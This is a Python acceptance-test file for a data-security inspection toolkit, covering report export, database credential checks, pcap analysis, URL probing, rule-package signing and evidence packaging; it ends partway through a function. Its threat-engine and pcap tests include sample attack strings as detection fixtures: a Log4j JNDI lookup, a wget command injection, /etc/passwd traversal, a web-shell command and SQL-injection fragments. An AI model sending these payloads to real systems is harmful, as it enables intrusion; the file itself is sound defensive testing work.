# -*- coding: utf-8 -*-
"""技术核查工具独立运行（P0/P1/P2）验收测试。

覆盖：统一运行时（导出/报告/审计）、凭据 CSV、并发、只读断言、弱口令锁定保护、
pcapng/流重组、URL 批量（含认证头）、字段映射/域名映射/GeoIP 导入、备份深层校验、
任务编排（交付包+清单哈希+加密包）、CLI 真实执行（fake MySQL）。
"""
import io
import json
import os
import socket
import struct
import subprocess
import sys
import tempfile
import threading
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

PASS = 0
FAIL = 0
NOTES_EXTRA = []


def check(name, cond, extra=""):
    global PASS, FAIL
    if cond:
        PASS += 1
        print(f"  [PASS] {name}")
    else:
        FAIL += 1
        print(f"  [FAIL] {name} {extra}")


def _fake_mysql_server():
    import test_db_probe as fake
    return fake.FakeServer(fake.my_handler_factory("mysql_native_password"))


# ============================================================
def test_runtime_exports():
    print("[1] 统一运行时：导出 / 报表 / 审计")
    import tool_runtime
    result = tool_runtime.new_result(
        "db-scan", targets=["mysql://10.0.0.5:3306"], authorization="AUTH-1",
        operator="tester", project_id=None)
    tool_runtime.add_findings(result, [
        {"rule_id": "X-1", "severity": "critical", "title": "测试严重问题",
         "evidence_summary": "说明", "target_text": "mysql://10.0.0.5",
         "samples": ["138****8000"]},
        {"rule_id": "X-2", "severity": "low", "title": "提示项",
         "evidence_summary": "说明2", "target_text": "mysql://10.0.0.5"},
    ])
    tool_runtime.finalize(result, time.monotonic())
    check("统计正确", result["summary"]["total"] == 2
          and result["summary"]["critical"] == 1, str(result["summary"]))
    d = tempfile.mkdtemp()
    paths = tool_runtime.export_all(result, d)
    check("JSON/CSV/XLSX 三格式导出",
          all(os.path.exists(p) for p in paths) and len(paths) == 3, str(paths))
    with open([p for p in paths if p.endswith(".json")][0], encoding="utf-8") as fh:
        data = json.load(fh)
    check("JSON 结构含 findings/summary",
          data["findings"][0]["rule_id"] == "X-1" and "summary" in data)
    docx = os.path.join(d, "r.docx")
    pdf = os.path.join(d, "r.pdf")
    tool_runtime.build_report(result, docx)
    tool_runtime.build_report(result, pdf)
    check("单工具 Word 报告生成", os.path.getsize(docx) > 8000)
    check("单工具 PDF 报告生成", os.path.getsize(pdf) > 8000)

    from database import DatabaseManager
    db = DatabaseManager(db_path=os.path.join(d, "runs.db"))
    run_id = tool_runtime.save_tool_run(db, result)
    runs = db.list_tool_runs()
    check("tool_runs 留痕（临时会话）",
          run_id and runs and runs[0]["session"] == "temp", str(runs[:1]))
    check("运行记录含统计与目标",
          runs[0]["findings_count"] == 2 and runs[0]["targets"])


def test_credentials_and_batch():
    print("[2] 凭据 CSV / 试连校验 / 并发核查 / 只读断言")
    import db_probe_engine
    d = tempfile.mkdtemp()
    srv = _fake_mysql_server()
    try:
        csv_path = os.path.join(d, "creds.csv")
        with io.open(csv_path, "w", encoding="utf-8-sig") as fh:
            fh.write("名称,类型,主机,端口,账号,口令,库名\n")
            fh.write(f"业务库,mysql,127.0.0.1,{srv.port},root,mysqlpass,appdb\n")
        rows = db_probe_engine.credentials_from_csv(csv_path)
        check("中文表头凭据解析", len(rows) == 1 and rows[0]["kind"] == "mysql"
              and rows[0]["port"] == srv.port, str(rows))
        verified = db_probe_engine.verify_credentials(rows)
        check("凭据试连校验通过", verified and verified[0]["ok"], str(verified))
        check("试连返回只读断言字段", "readonly" in verified[0])

        from sensitive_scanner import load_sensitive_patterns
        reports = db_probe_engine.probe_many_databases(
            rows, load_sensitive_patterns(), max_workers=2)
        check("批量核查执行", len(reports) == 1 and reports[0]["connected"])
        check("批量核查命中存储敏感",
              any(f["rule_id"].startswith("DBSTOR-")
                  for f in reports[0]["findings"]))
        check("只读断言字段返回", "readonly" in reports[0])
    finally:
        srv.close()


def test_weak_lock_protection():
    print("[3] 弱口令锁定保护")
    import db_probe_engine
    srv = _fake_mysql_server()
    try:
        meta = {}
        findings = db_probe_engine.test_weak_passwords(
            "127.0.0.1", srv.port, "mysql", ["root"], max_failures_per_user=2,
            meta=meta)
        check("强口令不误报", findings == [])
        check("失败次数受限于锁定保护", meta["attempts"] <= 2, str(meta))
        check("产生锁定保护提示", bool(meta["warnings"]), str(meta))
    finally:
        srv.close()


def _eth_ip_tcp(payload, src="10.0.0.5", dst="93.184.216.34", seq=1):
    eth = b"\x00\x11\x22\x33\x44\x55" + b"\x66\x77\x88\x99\xaa\xbb" + b"\x08\x00"
    ip = struct.pack("!BBHHHBBH4s4s", 0x45, 0, 20 + 20 + len(payload), 0, 0,
                     64, 6, 0, socket.inet_aton(src), socket.inet_aton(dst))
    tcp = struct.pack("!HHIIBBHHH", 40000, 80, seq, 1, 0x50, 0x18, 1024, 0, 0)
    return eth + ip + tcp + payload


def _write_pcapng(path, payloads):
    with open(path, "wb") as fh:
        shb_body = struct.pack("<IHHq", 0x1A2B3C4D, 1, 0, -1)
        fh.write(struct.pack("<II", 0x0A0D0D0A, 28) + shb_body + struct.pack("<I", 28))
        idb_body = struct.pack("<HHI", 1, 0, 65535)
        fh.write(struct.pack("<II", 1, 20) + idb_body + struct.pack("<I", 20))
        for i, payload in enumerate(payloads):
            pkt = _eth_ip_tcp(payload, seq=1000 + i * 2000)
            pad = (4 - len(pkt) % 4) % 4
            body = struct.pack("<IIIII", 0, 0, i * 1000, len(pkt), len(pkt)) \
                + pkt + b"\x00" * pad
            total = 12 + len(body)
            fh.write(struct.pack("<II", 6, total) + body + struct.pack("<I", total))


def test_pcap_enhanced():
    print("[4] pcapng 解析 / TCP 流重组")
    import pcap_engine
    from sensitive_scanner import load_sensitive_patterns
    d = tempfile.mkdtemp()
    ng = os.path.join(d, "t.pcapng")
    req = (b"GET /api/user?phone=13800138000 HTTP/1.1\r\n"
           b"Host: app.example.com\r\n\r\n")
    _write_pcapng(ng, [req])
    r = pcap_engine.analyze_pcap(ng, patterns=load_sensitive_patterns())
    check("pcapng 可解析", r["packets"] == 1, str(r["packets"]))
    check("pcapng HTTP 识别", r["http_requests"] >= 1)
    ids = {f["rule_id"] for f in r["findings"]}
    check("pcapng 敏感数据检出", any(i.startswith("PCAP-SENS-") for i in ids), str(ids))

    # 跨包请求：SQLi 关键字被拆在两个报文
    p1 = b"GET /q?x=1%20union%20"
    p2 = b"select%201 HTTP/1.1\r\nHost: a\r\n\r\n"
    pcap = os.path.join(d, "split.pcap")
    with open(pcap, "wb") as fh:
        fh.write(struct.pack("<IHHiIII", 0xA1B2C3D4, 2, 4, 0, 0, 65535, 1))
        for i, payload in enumerate([p1, p2]):
            pkt = _eth_ip_tcp(payload, seq=1 + i * len(p1))
            fh.write(struct.pack("<IIII", int(time.time()), 0, len(pkt), len(pkt)))
            fh.write(pkt)
    r2 = pcap_engine.analyze_pcap(pcap)
    ids2 = {f["rule_id"] for f in r2["findings"]}
    check("流重组后检出跨包 SQLi", "PCAP-HTTP-SQLI" in ids2, str(ids2))
    r3 = pcap_engine.analyze_paths([ng, pcap])
    check("批量抓包汇总", r3["packets"] == 3 and len(r3["files"]) == 2,
          f"{r3['packets']}/{len(r3['files'])}")


def test_api_batch_and_headers():
    print("[5] URL 批量 / 认证头 / 限速重试")
    import http.server
    import web_probe

    seen_cookie = {"v": ""}

    class Handler(http.server.BaseHTTPRequestHandler):
        def do_GET(self):
            seen_cookie["v"] = self.headers.get("Cookie", "")
            if self.path == "/openapi.json":
                body = json.dumps({"openapi": "3.0.0",
                                   "paths": {"/api/a": {"get": {}}}}).encode()
            else:
                body = b"<html>ok</html>"
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, *args):
            pass

    srv = http.server.HTTPServer(("127.0.0.1", 0), Handler)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    d = tempfile.mkdtemp()
    urls_file = os.path.join(d, "urls.txt")
    with io.open(urls_file, "w", encoding="utf-8") as fh:
        fh.write(f"http://127.0.0.1:{srv.server_port}/\n"
                 f"http://127.0.0.1:{srv.server_port}/openapi.json\n")
    try:
        urls = web_probe.load_url_list(urls_file)
        check("URL 清单读取", len(urls) == 2)
        results = web_probe.probe_many(
            urls, probe_level="standard", concurrency=2, delay=0,
            retries=1, headers={"Cookie": "SESSION=abc"})
        check("批量探测返回 2 项", len(results) == 2)
        ok = [r for r in results if not r.get("error")]
        check("全部探测成功", len(ok) == 2, str([r.get("error") for r in results]))
        check("认证头透传", seen_cookie["v"] == "SESSION=abc", seen_cookie["v"])
        ids = {f["rule_id"] for r in ok for f in r.get("findings", [])}
        check("接口文档暴露检出", "WEB-API-DOC-EXPOSED" in ids, str(ids))
    finally:
        srv.shutdown()


def test_outbound_adapters():
    print("[6] 日志字段映射 / 域名映射 / GeoIP 导入")
    import outbound_engine as oe
    maps = oe.load_field_maps()
    check("内置字段映射模板", "firewall_generic" in maps and "aws_vpc_flow" in maps)
    d = tempfile.mkdtemp()
    log = os.path.join(d, "fw.csv")
    with io.open(log, "w", encoding="utf-8-sig") as fh:
        fh.write("srcaddr,dstaddr,dstport,protocol,bytes_out\n")
        fh.write("10.0.0.5,52.1.2.3,443,tcp,1024\n")
    rows = oe.load_connections(log, maps["firewall_generic"])
    check("字段映射生效", rows and rows[0]["src_ip"] == "10.0.0.5"
          and rows[0]["dst_ip"] == "52.1.2.3", str(rows[:1]))

    dom = os.path.join(d, "dns.csv")
    with io.open(dom, "w", encoding="utf-8-sig") as fh:
        fh.write("domain,ip\napi.example.com,13.124.1.1\n")
    dmap = oe.load_domain_map(dom)
    check("域名映射读取", dmap.get("api.example.com") == "13.124.1.1")
    rows2 = [{"src_ip": "10.0.0.5", "dst_ip": "", "port": "443",
              "proto": "tcp", "bytes": "10", "app": "CRM",
              "user": "", "domain": "api.example.com", "dst_domain": ""}]
    result = oe.analyze_outbound(rows2, domain_map=dmap)
    check("域名经映射判为出境", len(result["outbound"]) == 1
          and result["outbound"][0]["region"] == "KR", str(result["outbound"]))

    geo_csv = os.path.join(d, "geo.csv")
    with io.open(geo_csv, "w", encoding="utf-8-sig") as fh:
        fh.write("cidr,region,org\n")
        for i in range(25):
            fh.write(f"10.{i}.0.0/16,US,test-{i}\n")
    out_json = os.path.join(d, "geoip_cidrs.json")
    info = oe.import_geoip_csv(geo_csv, out_json)
    check("GeoIP 导入写盘", info["entries"] == 25 and os.path.exists(out_json))
    geo = oe._load_geo(os.path.dirname(out_json))
    check("导入后覆盖度达标", len(geo) == 25, str(len(geo)))


def test_backup_deep():
    print("[7] 备份深层校验（还原/截断）")
    from backup_verify import verify_backup_file
    d = tempfile.mkdtemp()
    import sqlite3
    db_path = os.path.join(d, "b.sqlite")
    conn = sqlite3.connect(db_path)
    conn.execute("CREATE TABLE t (id INTEGER)")
    conn.commit()
    conn.close()
    info = verify_backup_file(db_path)
    check("SQLite 还原验证通过", info["ok"] and "SQLite 临时副本还原验证通过"
          in "；".join(info["checks"]))

    dump = os.path.join(d, "dump.sql")
    with io.open(dump, "w", encoding="utf-8") as fh:
        fh.write("CREATE TABLE a (id INT);\nINSERT INTO a VALUES (1)\n")
    info2 = verify_backup_file(dump)
    check("截断 SQL 备份被识别", not info2["ok"], str(info2["issues"]))

    full = os.path.join(d, "full.sql")
    with io.open(full, "w", encoding="utf-8") as fh:
        fh.write("CREATE TABLE a (id INT);\nINSERT INTO a VALUES (1);\n")
    info3 = verify_backup_file(full)
    check("完整 SQL 备份通过", info3["ok"], str(info3["issues"]))


def test_orchestrator_bundle():
    print("[8] 任务编排与交付包")
    import tool_orchestrator
    d = tempfile.mkdtemp()
    import sqlite3
    db_path = os.path.join(d, "b.sqlite")
    conn = sqlite3.connect(db_path)
    conn.execute("CREATE TABLE t (id INTEGER)")
    conn.commit()
    conn.close()
    pcap = os.path.join(d, "t.pcap")
    pkt = _eth_ip_tcp(b"GET /a?id=1%20union%20select%202 HTTP/1.1\r\nHost: a\r\n\r\n")
    with open(pcap, "wb") as fh:
        fh.write(struct.pack("<IHHiIII", 0xA1B2C3D4, 2, 4, 0, 0, 65535, 1))
        fh.write(struct.pack("<IIII", int(time.time()), 0, len(pkt), len(pkt)))
        fh.write(pkt)
    spec = {
        "name": "测试批处理", "authorization": "AUTH-9", "operator": "tester",
        "tasks": [
            {"tool": "backup", "files": [db_path]},
            {"tool": "pcap", "files": [pcap]},
        ],
    }
    bundle = tool_orchestrator.run_task(spec, output_dir=os.path.join(d, "out"))
    check("两个任务均完成", len(bundle["results"]) == 2)
    check("清单含 SHA-256", all(len(f["sha256"]) == 64
                                for f in bundle["manifest"]["files"]))
    check("交付包生成", os.path.exists(bundle["bundle_path"]))
    import zipfile
    with zipfile.ZipFile(bundle["bundle_path"]) as zf:
        names = zf.namelist()
    check("交付包含清单与报告", "manifest.json" in names
          and any(n.startswith("reports/") for n in names), str(names[:5]))

    enc_spec = dict(spec)
    enc_spec["password"] = "Auth#2026"
    bundle2 = tool_orchestrator.run_task(enc_spec, output_dir=os.path.join(d, "out2"))
    from utils_zipcrypto import verify_encrypted_zip
    check("口令保护交付包可解密",
          verify_encrypted_zip(bundle2["bundle_path"], "Auth#2026"))


def test_cli_end_to_end():
    print("[9] CLI 独立运行（fake MySQL 真实执行）")
    d = tempfile.mkdtemp()
    srv = _fake_mysql_server()
    try:
        out_dir = os.path.join(d, "cli_out")
        proc = subprocess.run(
            [sys.executable, "tool_cli.py", "db-scan",
             "--host", "127.0.0.1", "--port", str(srv.port),
             "--kind", "mysql", "--user", "root", "--password", "mysqlpass",
             "--authorization", "AUTH-CLI-1", "--operator", "cli",
             "--out", out_dir],
            capture_output=True, text=True, timeout=120)
        check("CLI 退出码 0", proc.returncode == 0,
              (proc.stderr or "")[-300:])
        jsons = [f for f in os.listdir(out_dir) if f.endswith(".json")]
        check("CLI 输出 JSON", bool(jsons), str(os.listdir(out_dir)))
        check("CLI 生成报告", os.path.isdir(os.path.join(out_dir, "reports")))
        check("CLI 输出的发现数 > 0", "条发现" in proc.stdout, proc.stdout[-200:])
    finally:
        srv.close()
    proc2 = subprocess.run([sys.executable, "tool_cli.py", "env-check"],
                           capture_output=True, text=True, timeout=60)
    check("env-check 可运行", proc2.returncode == 0 and "总体" in proc2.stdout)


def test_discovery_linkage():
    print("[10] 发现→工具联动（P1-2）")
    import layerb_engine
    findings = [
        {"target_text": "10.1.1.5:3306", "source_type": "layerb_scan"},
        {"target_text": "10.1.1.6:443", "source_type": "layerb_scan"},
        {"target_text": "10.1.1.7:6379"},
        {"target_text": "10.1.1.8:22"},
        {"target_text": "10.1.1.9"},
    ]
    cands = layerb_engine.discovery_candidates(findings)
    check("识别数据库目标（mysql+redis）",
          {(c["kind"], c["port"]) for c in cands["credentials"]}
          == {("mysql", 3306), ("redis", 6379)}, str(cands["credentials"]))
    check("识别 Web 目标", cands["urls"] == ["https://10.1.1.6:443/"],
          str(cands["urls"]))
    d = tempfile.mkdtemp()
    payload = os.path.join(d, "findings.json")
    with io.open(payload, "w", encoding="utf-8") as fh:
        json.dump({"findings": findings}, fh)
    out_dir = os.path.join(d, "disc")
    proc = subprocess.run(
        [sys.executable, "tool_cli.py", "discover", "--from-json", payload,
         "--out", out_dir],
        capture_output=True, text=True, timeout=60)
    check("CLI discover 执行", proc.returncode == 0, (proc.stderr or "")[-200:])
    check("生成凭据 CSV 与 URL 清单",
          os.path.exists(os.path.join(out_dir, "credentials.csv"))
          and os.path.exists(os.path.join(out_dir, "urls.txt")))


def test_project_mode_merges():
    print("[11] 合并后的项目模式（分级一致性 + 白名单抑制）")
    import tool_orchestrator
    from database import DatabaseManager
    d = tempfile.mkdtemp()
    db = DatabaseManager(db_path=os.path.join(d, "merge.db"))
    conn = db._get_connection()
    conn.execute("INSERT INTO projects (name, organization) VALUES ('合并测试','单位')")
    conn.commit()
    pid = conn.execute("SELECT id FROM projects").fetchone()[0]
    db._close_conn(conn)

    srv = _fake_mysql_server()
    try:
        spec = {"project_id": pid, "authorization": "AUTH-M", "operator": "tester"}
        task = {"credentials": [{"label": "业务库", "kind": "mysql",
                                 "host": "127.0.0.1", "port": srv.port,
                                 "user": "root", "password": "mysqlpass"}],
                "sensitive": True, "config_checks": True}
        res = tool_orchestrator._run_db_scan(task, spec, db=db)
        ids = {f["rule_id"] for f in res["findings"]}
        check("存储敏感命中", any(i.startswith("DBSTOR-") for i in ids), str(ids))
        check("分级一致性 finding（未登记台账）",
              "DBASSET-UNREGISTERED" in ids, str(ids))
    finally:
        srv.close()

    import http.server
    import threading
    class Handler(http.server.BaseHTTPRequestHandler):
        def do_GET(self):
            body = b"<html>ok</html>"
            self.send_response(200)
            self.send_header("Content-Type", "text/html")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)
        def log_message(self, *args):
            pass
    httpd = http.server.HTTPServer(("127.0.0.1", 0), Handler)
    threading.Thread(target=httpd.serve_forever, daemon=True).start()
    try:
        base = f"http://127.0.0.1:{httpd.server_port}/"
        db.add_layerb_whitelist(pid, "url", base, "测试抑制")
        spec = {"project_id": pid, "authorization": "AUTH-M", "operator": "tester"}
        res2 = tool_orchestrator._run_api({"urls": [base], "level": "standard"},
                                          spec, db=db)
        check("接口探测全程被白名单抑制",
              res2["summary"]["total"] == 0, str(res2["summary"]))
        check("抑制计数写入提示",
              any("白名单抑制" in w for w in res2["environment"]["warnings"]),
              str(res2["environment"]["warnings"]))
    finally:
        httpd.shutdown()


def test_api_inventory_persistence():
    print("[12] 接口清单台账落盘（项目模式）")
    import tool_orchestrator
    import http.server
    import threading
    from database import DatabaseManager
    d = tempfile.mkdtemp()
    db = DatabaseManager(db_path=os.path.join(d, "inv.db"))
    conn = db._get_connection()
    conn.execute("INSERT INTO projects (name, organization) VALUES ('清单测试','单位')")
    conn.commit()
    pid = conn.execute("SELECT id FROM projects").fetchone()[0]
    db._close_conn(conn)

    class Handler(http.server.BaseHTTPRequestHandler):
        def do_GET(self):
            if self.path == "/openapi.json":
                body = json.dumps({"openapi": "3.0.0",
                                   "paths": {"/api/x": {"get": {}},
                                             "/api/y": {"post": {}}}}).encode()
            else:
                body = b"<html>ok</html>"
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, *args):
            pass

    srv = http.server.HTTPServer(("127.0.0.1", 0), Handler)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    inv_path = os.path.join(os.path.dirname(os.path.abspath(__file__)),
                            "data", "api_inventory", f"project_{pid}.json")
    try:
        base = f"http://127.0.0.1:{srv.server_port}/"
        spec = {"project_id": pid, "authorization": "A", "operator": "t"}
        res = tool_orchestrator._run_api({"urls": [base], "level": "standard"},
                                         spec, db=db)
        check("接口清单文件已生成", os.path.exists(inv_path), inv_path)
        if os.path.exists(inv_path):
            with open(inv_path, encoding="utf-8") as fh:
                inv = json.load(fh)
            eps = {i["endpoint"] for i in inv}
            check("清单含枚举接口",
                  any("/api/x" in e for e in eps) and any("/api/y" in e for e in eps),
                  str(eps))
        check("运行提示含清单落盘", any("接口清单" in w
                                    for w in res["environment"]["warnings"]),
              str(res["environment"]["warnings"]))
    finally:
        srv.shutdown()
        if os.path.exists(inv_path):
            os.remove(inv_path)


def test_threat_engine():
    print("[13] A 威胁检测引擎（载荷规则 + 窗口 + ATT&CK）")
    import threat_engine
    text = ("GET /a?x=${jndi:ldap://evil/a} HTTP/1.1\r\n"
            "POST /cmd?cmd=;wget http://x/a.sh HTTP/1.1\r\n"
            "GET /../../../../etc/passwd HTTP/1.1\r\n"
            "GET /gate.php?cmd=whoami HTTP/1.1\r\n"
            "stratum+tcp://pool:3333")
    found = {f["rule_id"] for f in threat_engine.scan_payload(text)}
    check("Log4j 命中", "IDS-LOG4J" in found, str(found))
    check("命令注入命中", "IDS-CMDI" in found, str(found))
    check("路径遍历命中", "IDS-TRAVERSAL" in found, str(found))
    check("C2 特征命中", "IDS-C2" in found, str(found))
    check("挖矿特征命中", "IDS-MINER" in found, str(found))
    check("finding 带 ATT&CK 标注",
          all(f.get("mitre_tactic") for f in threat_engine.scan_payload(text)))

    # 窗口：端口扫描
    scan_events = [{"ts": i, "src_ip": "10.0.0.9", "dst_ip": "10.0.0.5",
                    "dst_port": 1000 + i, "proto": "TCP", "payload": ""}
                   for i in range(25)]
    win = {f["rule_id"] for f in threat_engine.scan_windows(scan_events)}
    check("端口扫描窗口命中", "IDS-WIN-PORTSCAN" in win, str(win))
    # DDoS
    ddos = [{"ts": i % 30, "src_ip": f"10.1.0.{i % 12}", "dst_ip": "10.0.0.5",
             "dst_port": 80, "proto": "TCP", "payload": ""} for i in range(130)]
    win2 = {f["rule_id"] for f in threat_engine.scan_windows(ddos)}
    check("DDoS 窗口命中", "IDS-WIN-DDOS" in win2, str(win2))
    # 暴力破解
    brute = [{"ts": i, "src_ip": "10.0.0.9", "dst_ip": "10.0.0.5",
              "dst_port": 22, "proto": "TCP", "payload": "Failed password for root"}
             for i in range(6)]
    win3 = {f["rule_id"] for f in threat_engine.scan_windows(brute)}
    check("暴力破解窗口命中", "IDS-WIN-BRUTE" in win3, str(win3))

    # pcap 集成
    import pcap_engine
    d = tempfile.mkdtemp()
    p = os.path.join(d, "t.pcap")
    payload = b"GET /x?q=${jndi:ldap://evil/a} HTTP/1.1\r\nHost: a\r\n\r\n"
    pkt = _eth_ip_tcp(payload)
    with open(p, "wb") as fh:
        fh.write(struct.pack("<IHHiIII", 0xA1B2C3D4, 2, 4, 0, 0, 65535, 1))
        fh.write(struct.pack("<IIII", int(time.time()), 0, len(pkt), len(pkt)))
        fh.write(pkt)
    r = pcap_engine.analyze_pcap(p)
    ids = {f["rule_id"] for f in r["findings"]}
    check("pcap 输出威胁 finding", "PCAP-IDS-LOG4J" in ids, str(ids))


def test_api_profile():
    print("[14] B 接口资产画像")
    import api_inventory as api_inv
    check("路径归一化（数字/查询）",
          api_inv.normalize_path("/api/user/123?x=1") == "/api/user/{id}")
    check("UUID 归一化",
          api_inv.normalize_path("/api/o/550e8400-e29b-41d4-a716-446655440000")
          == "/api/o/{id}")
    items = api_inv.enrich_endpoints(
        ["GET /api/user/123?phone=1", "DELETE /api/file/9", "POST /api/x"],
        unauth=True)
    levels = {i["endpoint"]: i["risk_level"] for i in items}
    check("未鉴权+敏感参数判高风险",
          levels.get("GET /api/user/123?phone=1") in ("high", "medium"),
          str(levels))
    check("DELETE 标记高危方法",
          any("高危方法" in i["risk_tags"] for i in items))
    check("画像去重（同方法+归一化路径）",
          len(items) == 3, str(len(items)))


def test_whitelist_validity():
    print("[15] C 白名单有效期 / 启用 / 导入导出")
    from database import DatabaseManager
    from layerb_engine import filter_findings_by_whitelist
    d = tempfile.mkdtemp()
    db = DatabaseManager(db_path=os.path.join(d, "wl.db"))
    conn = db._get_connection()
    conn.execute("INSERT INTO projects (name, organization) VALUES ('白','单位')")
    conn.commit()
    pid = conn.execute("SELECT id FROM projects").fetchone()[0]
    db._close_conn(conn)
    db.add_layerb_whitelist(pid, "url", "https://expired.example.com",
                            "过期", effective_to="2020-01-01")
    db.add_layerb_whitelist(pid, "url", "https://disabled.example.com",
                            "停用", enabled=False)
    db.add_layerb_whitelist(pid, "url", "https://active.example.com", "有效")
    rules = db.list_layerb_whitelist(pid)
    findings = [
        {"target_text": "https://expired.example.com/a", "title": "x"},
        {"target_text": "https://disabled.example.com/a", "title": "x"},
        {"target_text": "https://active.example.com/a", "title": "x"},
    ]
    kept, suppressed, _ = filter_findings_by_whitelist(findings, rules)
    check("过期规则不再抑制", suppressed == 1 and len(kept) == 2,
          f"{suppressed}/{len(kept)}")
    exported = db.export_layerb_whitelist(pid)
    check("导出含有效期/启用字段",
          exported and "enabled" in exported[0] and "effective_to" in exported[0])
    result = db.import_layerb_whitelist(pid, exported)
    check("导入回灌（重复也计数）", result["imported"] == len(exported), str(result))


def test_snapshot_records():
    print("[16] D 基线记录级对比 + Excel")
    import snapshot_compare
    from database import DatabaseManager
    d = tempfile.mkdtemp()
    db = DatabaseManager(db_path=os.path.join(d, "snap.db"))
    conn = db._get_connection()
    conn.execute("INSERT INTO projects (name, organization) VALUES ('快照','单位')")
    conn.commit()
    pid = conn.execute("SELECT id FROM projects").fetchone()[0]
    conn.execute("INSERT INTO risks (project_id, risk_dimension, risk_category, "
                 "risk_description) VALUES (?, '管理', '制度', '缺少制度')", (pid,))
    conn.execute("INSERT INTO evidence_findings (project_id, source_type, rule_id, "
                 "severity, title, status) VALUES (?, 'db_probe', 'R1', 'high', "
                 "'表A明文', 'pending')", (pid,))
    conn.commit()
    db._close_conn(conn)
    old = snapshot_compare.collect_records(db, pid)
    # 变更：风险改描述、证据确认、新增资产
    conn = db._get_connection()
    conn.execute("UPDATE risks SET risk_description='制度已补' WHERE project_id=?", (pid,))
    conn.execute("UPDATE evidence_findings SET status='confirmed' WHERE project_id=?", (pid,))
    conn.execute("INSERT INTO data_asset_structured (project_id, app_system, "
                 "table_name, field_name) VALUES (?, 'CRM', 'users', 'phone')", (pid,))
    conn.commit()
    db._close_conn(conn)
    new = snapshot_compare.collect_records(db, pid)
    diff = snapshot_compare.diff_records(old, new)
    s = diff["summary"]
    check("记录级差异（新增1/变更2）",
          s["added"] == 1 and s["changed"] == 2 and s["removed"] == 0, str(s))
    xlsx = os.path.join(d, "cmp.xlsx")
    snapshot_compare.write_compare_xlsx(diff, xlsx)
    check("Excel 对比文件生成", os.path.getsize(xlsx) > 4000)
    from openpyxl import load_workbook
    wb = load_workbook(xlsx)
    check("含概览/新增/删除/变更表",
          {"概览", "新增", "删除"} <= set(wb.sheetnames), str(wb.sheetnames))


def test_rulepack_and_policy():
    print("[17] E 规则包签名/安装/回滚 + 策略模板")
    import rule_package
    import policy_engine
    d = tempfile.mkdtemp()
    rules_dir = os.path.join(d, "rules")
    os.makedirs(rules_dir)
    # 生成密钥
    priv = os.path.join(d, "priv.pem")
    pub = os.path.join(d, "pub.pem")
    keys = rule_package.generate_keypair(priv, pub, bits=2048)
    check("密钥对生成", os.path.getsize(keys["private"]) > 1000
          and os.path.getsize(keys["public"]) > 400)
    # 规则文件
    f1 = os.path.join(rules_dir, "weak_passwords.txt")
    with io.open(f1, "w", encoding="utf-8") as fh:
        fh.write("123456\npassword\n")
    f2 = os.path.join(rules_dir, "threat_windows.json")
    with io.open(f2, "w", encoding="utf-8") as fh:
        fh.write('{"window_seconds": 120}')
    pkg = os.path.join(d, "rules.zip")
    rule_package.build_package("现场规则包", "1.2.0", [f1, f2], pkg, priv)
    result = rule_package.verify_package(pkg, pub)
    check("验签通过", result["ok"] and result["manifest"]["name"] == "现场规则包",
          str(result["errors"]))
    # 篡改
    tampered = os.path.join(d, "tampered.zip")
    with __import__("zipfile").ZipFile(pkg) as src, __import__("zipfile").ZipFile(tampered, "w") as dst:
        for name in src.namelist():
            data = src.read(name)
            if name == "weak_passwords.txt":
                data = data + b"hacked"
            dst.writestr(name, data)
    check("篡改包被拒", not rule_package.verify_package(tampered, pub)["ok"])
    # 安装 → 回滚
    old_content = open(f1, "rb").read()
    with io.open(f1, "w", encoding="utf-8") as fh:
        fh.write("old\n")
    install = rule_package.install_package(pkg, rules_dir, pub)
    check("安装覆盖并备份", install["ok"] and "weak_passwords.txt" in install["files"])
    check("安装后内容为新规则",
          "123456" in open(f1, encoding="utf-8", errors="ignore").read())
    rollback = rule_package.rollback(rules_dir)
    check("回滚恢复旧文件",
          "old" in open(f1, encoding="utf-8", errors="ignore").read()
          or rollback["restored"], str(rollback))

    # 策略
    tpls = policy_engine.list_templates()
    check("内置策略模板 ≥3", len(tpls) >= 3)
    policy = policy_engine.load_policy()
    task = policy_engine.apply_to_task({}, policy, "db-scan")
    check("策略套用到 DB 任务",
          task.get("sampling") and "max_tables" in task["sampling"])
    out_policy = os.path.join(d, "policy.json")
    policy_engine.export_policy(policy, out_policy)
    check("策略导出可回读",
          policy_engine.load_policy(out_policy)["name"] == policy["name"])

    # CLI 路径（防止参数名回归）
    cli_pkg = os.path.join(d, "cli_pkg.zip")
    r = subprocess.run(
        [sys.executable, "tool_cli.py", "rulepack", "--action", "sign",
         "--name", "CLI包", "--version", "1.0.0", "--files", f1,
         "--out", cli_pkg, "--key", priv],
        capture_output=True, text=True, timeout=90)
    check("CLI rulepack sign", r.returncode == 0, (r.stderr or "")[-160:])
    r2 = subprocess.run(
        [sys.executable, "tool_cli.py", "rulepack", "--action", "verify",
         "--package", cli_pkg, "--public", pub],
        capture_output=True, text=True, timeout=90)
    check("CLI rulepack verify", r2.returncode == 0, (r2.stderr or "")[-160:])


def test_evidence_package():
    print("[18] F 取证包（链式哈希 + AES）")
    import evidence_package
    d = tempfile.mkdtemp()
    f1 = os.path.join(d, "报告.docx")
    f2 = os.path.join(d, "清单.json")
    open(f1, "wb").write(os.urandom(3000))
    io.open(f2, "w", encoding="utf-8").write('{"a":1}')
    evi = os.path.join(d, "case.evi")
    evidence_package.build_evi([f1, (f2, "证据/清单.json")], evi, "Evid#2026",
                               {"operator": "t", "authorization": "A"})
    check("取证包生成", os.path.getsize(evi) > 1000)
    info = evidence_package.verify_evi(evi, "Evid#2026")
    check("正确口令校验通过", info["ok"] and len(info["files"]) == 2,
          str(info["errors"]))
    check("manifest 含 root_hash 与 meta",
          info["manifest"].get("root_hash") and info["manifest"]["meta"]["operator"] == "t")
    check("错误口令失败", not evidence_package.verify_evi(evi, "bad")["ok"])
    raw = bytearray(open(evi, "rb").read())
    raw[-10] ^= 0xFF
    bad = os.path.join(d, "bad.evi")
    open(bad, "wb").write(raw)
    check("篡改包失败", not evidence_package.verify_evi(bad, "Evid#2026")["ok"])


def test_report_xlsx_and_logo():
    print("[19] G Excel 报告 + Logo")
    import base64
    from ui.report.exporter_xlsx import export_report_xlsx
